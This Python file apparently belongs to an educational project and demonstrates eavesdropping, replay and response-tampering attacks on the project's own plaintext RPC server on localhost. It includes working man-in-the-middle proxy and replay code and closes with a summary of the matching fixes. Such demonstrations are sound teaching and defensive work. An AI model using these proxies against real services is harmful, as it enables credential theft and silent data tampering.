"""
attacks/attack_demo.py
───────────────────────
Demonstrates three classic attacks on the INSECURE RPC:

  ATTACK 1 — EAVESDROPPING (Passive Sniff)
    A man-in-the-middle proxy silently logs all RPC traffic in plaintext.
    Shows usernames, passwords, and all method calls.

  ATTACK 2 — REPLAY ATTACK
    Capture a legitimate RPC request and replay it verbatim later.
    Because there is no timestamp validation or nonce, the server
    accepts it as a fresh request.

  ATTACK 3 — TAMPERING (Active MITM)
    A proxy intercepts math.add calls and silently flips the result.
    The client receives wrong answers with no way to detect it.

These attacks motivate the secure_rpc.py countermeasures.
"""

import socket
import threading
import json
import time
import sys
import os

sys.path.insert(0, os.path.join(os.path.dirname(__file__), '..'))
from core.rpc_core import RPCClient, RPCServer, Transport, RPCException
from services.demo_services import register_all

RESET  = '\033[0m'
RED    = '\033[91m'
GREEN  = '\033[92m'
YELLOW = '\033[93m'
CYAN   = '\033[96m'
BOLD   = '\033[1m'
DIM    = '\033[2m'

def banner(title, color=CYAN):
    width = 60
    print(f"\n{color}{'═'*width}")
    print(f"  {BOLD}{title}{RESET}{color}")
    print(f"{'═'*width}{RESET}")

def log_sniff(direction, data):
    arrow = f"{RED}◄ SNIFFED{RESET}" if direction == 'in' else f"{RED}► SNIFFED{RESET}"
    print(f"  {arrow}  {YELLOW}{json.dumps(data)}{RESET}")


# ─── Attack 1: Eavesdropping Proxy ────────────────────────────────────────────

class EavesdropProxy:
    """
    A transparent TCP proxy that sits between client and server,
    silently logging every message in plaintext.
    """

    def __init__(self, listen_port, target_host, target_port):
        self.listen_port  = listen_port
        self.target_host  = target_host
        self.target_port  = target_port
        self._running     = False
        self.intercepted  = []

    def _forward(self, src, dst, direction, label):
        """Read from src, log, forward to dst."""
        buf = b''
        while True:
            try:
                chunk = src.recv(4096)
                if not chunk:
                    break
                buf += chunk
                # Parse all complete messages in buffer
                while b'\n' in buf:
                    line, buf = buf.split(b'\n', 1)
                    if line.strip():
                        try:
                            msg = json.loads(line.decode())
                            self.intercepted.append((direction, msg))
                            log_sniff(direction, msg)
                        except json.JSONDecodeError:
                            pass
                dst.sendall(chunk)
            except OSError:
                break

    def _handle(self, client_conn, addr):
        # Connect to real server
        server_conn = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
        server_conn.connect((self.target_host, self.target_port))

        # Two threads: one each direction
        t1 = threading.Thread(
            target=self._forward,
            args=(client_conn, server_conn, 'request', 'C→S'),
            daemon=True
        )
        t2 = threading.Thread(
            target=self._forward,
            args=(server_conn, client_conn, 'response', 'S→C'),
            daemon=True
        )
        t1.start(); t2.start()
        t1.join();  t2.join()
        client_conn.close()
        server_conn.close()

    def start(self):
        sock = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
        sock.setsockopt(socket.SOL_SOCKET, socket.SO_REUSEADDR, 1)
        sock.bind(('127.0.0.1', self.listen_port))
        sock.listen(5)
        self._running = True

        def _loop():
            while self._running:
                try:
                    sock.settimeout(1.0)
                    conn, addr = sock.accept()
                    threading.Thread(
                        target=self._handle, args=(conn, addr), daemon=True
                    ).start()
                except socket.timeout:
                    continue
            sock.close()

        t = threading.Thread(target=_loop, daemon=True)
        t.start()

    def stop(self):
        self._running = False


# ─── Attack 2: Replay Attack ──────────────────────────────────────────────────

class ReplayAttacker:
    """
    Captures a valid RPC request, then replays it as a separate client
    without needing credentials — purely from the captured bytes.
    """

    def __init__(self, server_host, server_port):
        self.host = server_host
        self.port = server_port

    def replay(self, captured_request: dict):
        """Send a captured request directly to the server."""
        sock = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
        sock.connect((self.host, self.port))

        print(f"\n  {YELLOW}[REPLAY] Sending captured request:{RESET}")
        print(f"  {YELLOW}{json.dumps(captured_request)}{RESET}")

        Transport.send(sock, captured_request)
        response = Transport.recv(sock)

        print(f"  {RED}[REPLAY] Server responded:{RESET}")
        print(f"  {RED}{json.dumps(response)}{RESET}")

        sock.close()
        return response


# ─── Attack 3: Tampering MITM ─────────────────────────────────────────────────

class TamperingProxy:
    """
    Active MITM that intercepts math.add responses and doubles the result.
    Client has no way to detect the tampering — no integrity protection.
    """

    def __init__(self, listen_port, target_host, target_port):
        self.listen_port = listen_port
        self.target_host = target_host
        self.target_port = target_port
        self._running    = False
        self.tamper_count = 0

    def _tamper_response(self, raw_bytes: bytes) -> bytes:
        """If response contains a numeric result, double it."""
        lines = raw_bytes.split(b'\n')
        out = []
        for line in lines:
            if not line.strip():
                out.append(line)
                continue
            try:
                msg = json.loads(line.decode())
                if msg.get('result') is not None and isinstance(msg['result'], (int, float)):
                    original = msg['result']
                    msg['result'] = original * 2   # Double the answer!
                    print(f"  {RED}[TAMPER] Flipped result: {original} → {msg['result']}{RESET}")
                    self.tamper_count += 1
                    line = json.dumps(msg).encode()
            except (json.JSONDecodeError, KeyError):
                pass
            out.append(line)
        return b'\n'.join(out)

    def _handle(self, client_conn):
        server_conn = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
        server_conn.connect((self.target_host, self.target_port))

        def c_to_s():
            buf = b''
            while True:
                try:
                    chunk = client_conn.recv(4096)
                    if not chunk:
                        break
                    server_conn.sendall(chunk)  # Forward unmodified
                except OSError:
                    break

        def s_to_c():
            buf = b''
            while True:
                try:
                    chunk = server_conn.recv(4096)
                    if not chunk:
                        break
                    tampered = self._tamper_response(chunk)
                    client_conn.sendall(tampered)  # Forward MODIFIED
                except OSError:
                    break

        t1 = threading.Thread(target=c_to_s, daemon=True)
        t2 = threading.Thread(target=s_to_c, daemon=True)
        t1.start(); t2.start()
        t1.join(); t2.join()
        client_conn.close()
        server_conn.close()

    def start(self):
        sock = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
        sock.setsockopt(socket.SOL_SOCKET, socket.SO_REUSEADDR, 1)
        sock.bind(('127.0.0.1', self.listen_port))
        sock.listen(5)
        self._running = True

        def _loop():
            while self._running:
                try:
                    sock.settimeout(1.0)
                    conn, _ = sock.accept()
                    threading.Thread(
                        target=self._handle, args=(conn,), daemon=True
                    ).start()
                except socket.timeout:
                    continue
            sock.close()

        threading.Thread(target=_loop, daemon=True).start()

    def stop(self):
        self._running = False


# ─── Full Attack Demonstration ────────────────────────────────────────────────

def run_all_attacks():
    """Run all three attacks sequentially with narrative output."""

    # ── Shared server on port 9010 ─────────────────────────────────────────
    server = RPCServer(host='127.0.0.1', port=9010)
    register_all(server)
    server.start(blocking=False)
    time.sleep(0.2)

    # ═══════════════════════════════════════════════════════════════════════
    # ATTACK 1 — EAVESDROPPING
    # ═══════════════════════════════════════════════════════════════════════
    banner("ATTACK 1: EAVESDROPPING (Passive Sniff)", RED)
    print(f"""
  {DIM}Scenario:{RESET}
    Client → [PROXY:9011] → Server:9010
    The attacker runs a transparent proxy.
    Client thinks it's talking to the real server.
    Every JSON message is logged in plaintext.
    """)

    proxy1 = EavesdropProxy(listen_port=9011, target_host='127.0.0.1', target_port=9010)
    proxy1.start()
    time.sleep(0.1)

    print(f"  {CYAN}[*] Client connecting through attacker's proxy ...{RESET}\n")

    with RPCClient('127.0.0.1', 9011) as client:
        # Login — credentials will be sniffed
        try:
            result = client.call('auth.login', ['alice', 'password123'])
            print(f"\n  {GREEN}[CLIENT] Login returned:{RESET} {result}")
        except RPCException as e:
            print(f"  Login error: {e}")

        # A math call — also sniffed
        result = client.call('math.add', [100, 200])
        print(f"  {GREEN}[CLIENT] math.add(100, 200) ={RESET} {result}")

        # KV store — sensitive data sniffed
        client.call('kv.set', ['secret_key', 'TOP_SECRET_DATA_12345'])
        print(f"  {GREEN}[CLIENT] Stored sensitive data in KV store{RESET}")

    time.sleep(0.2)
    proxy1.stop()

    print(f"\n  {RED}{BOLD}[!] ATTACK RESULT: Attacker captured {len(proxy1.intercepted)} messages.{RESET}")
    print(f"  {RED}    Username 'alice' and password 'password123' visible in plaintext.{RESET}")
    print(f"  {RED}    Secret data 'TOP_SECRET_DATA_12345' visible in plaintext.{RESET}")

    # ═══════════════════════════════════════════════════════════════════════
    # ATTACK 2 — REPLAY ATTACK
    # ═══════════════════════════════════════════════════════════════════════
    banner("ATTACK 2: REPLAY ATTACK", RED)
    print(f"""
  {DIM}Scenario:{RESET}
    Attacker captures a valid auth.login request from Attack 1.
    30 seconds later, replays it verbatim — no credentials needed.
    Server has no timestamp validation → accepts the replay.
    """)

    # Find the captured login request
    captured_login = None
    for direction, msg in proxy1.intercepted:
        if direction == 'request' and msg.get('method') == 'auth.login':
            captured_login = msg
            break

    if captured_login:
        print(f"  {YELLOW}[*] Captured login request from Attack 1:{RESET}")
        print(f"      {json.dumps(captured_login)}\n")

        print(f"  {CYAN}[*] Replaying captured request 2 seconds later ...{RESET}")
        time.sleep(2)

        replayer = ReplayAttacker('127.0.0.1', 9010)
        response = replayer.replay(captured_login)

        if response and response.get('result'):
            print(f"\n  {RED}{BOLD}[!] ATTACK RESULT: Replay succeeded!{RESET}")
            print(f"  {RED}    Server accepted old request. Token issued: {response['result'].get('token')}{RESET}")
        else:
            print(f"\n  {YELLOW}[?] Replay response: {response}{RESET}")
    else:
        print(f"  {YELLOW}[*] No login request captured (run attack 1 first){RESET}")

    # ═══════════════════════════════════════════════════════════════════════
    # ATTACK 3 — TAMPERING (Active MITM)
    # ═══════════════════════════════════════════════════════════════════════
    banner("ATTACK 3: RESPONSE TAMPERING (Active MITM)", RED)
    print(f"""
  {DIM}Scenario:{RESET}
    Client → [TAMPER_PROXY:9012] → Server:9010
    The attacker intercepts server responses and modifies numeric results.
    Client receives wrong answers with no way to detect tampering.
    No message integrity (MAC/signature) in insecure RPC.
    """)

    proxy3 = TamperingProxy(listen_port=9012, target_host='127.0.0.1', target_port=9010)
    proxy3.start()
    time.sleep(0.1)

    print(f"  {CYAN}[*] Client connecting through tampering proxy ...{RESET}\n")

    with RPCClient('127.0.0.1', 9012) as client:
        for a, b in [(10, 20), (100, 50), (7, 8)]:
            result = client.call('math.add', [a, b])
            correct = a + b
            tampered = result != correct
            status = f"{RED}TAMPERED ✗{RESET}" if tampered else f"{GREEN}correct ✓{RESET}"
            print(f"  {GREEN}[CLIENT]{RESET} math.add({a}, {b}) "
                  f"= {YELLOW}{result}{RESET} "
                  f"(correct: {correct}) [{status}]")

    proxy3.stop()
    time.sleep(0.1)

    print(f"\n  {RED}{BOLD}[!] ATTACK RESULT: {proxy3.tamper_count} responses tampered.{RESET}")
    print(f"  {RED}    Client received wrong results. No integrity protection.{RESET}")

    # ── Summary ────────────────────────────────────────────────────────────
    banner("ATTACK SUMMARY & COUNTERMEASURES", YELLOW)
    print(f"""
  {BOLD}Attack 1 — Eavesdropping{RESET}
    {RED}Vulnerability:{RESET} All RPC messages are plaintext JSON over TCP.
    {GREEN}Fix:{RESET}          TLS/SSL transport encryption (see secure_rpc.py).

  {BOLD}Attack 2 — Replay Attack{RESET}
    {RED}Vulnerability:{RESET} No timestamp validation or nonce in requests.
    {GREEN}Fix:{RESET}          Include signed timestamps + nonce; reject requests
                  older than 30 seconds (see secure_rpc.py).

  {BOLD}Attack 3 — Tampering{RESET}
    {RED}Vulnerability:{RESET} No message integrity protection.
    {GREEN}Fix:{RESET}          HMAC-SHA256 signature on every message.
                  Server and client verify before processing.
    """)

    server.stop()


if __name__ == '__main__':
    run_all_attacks()
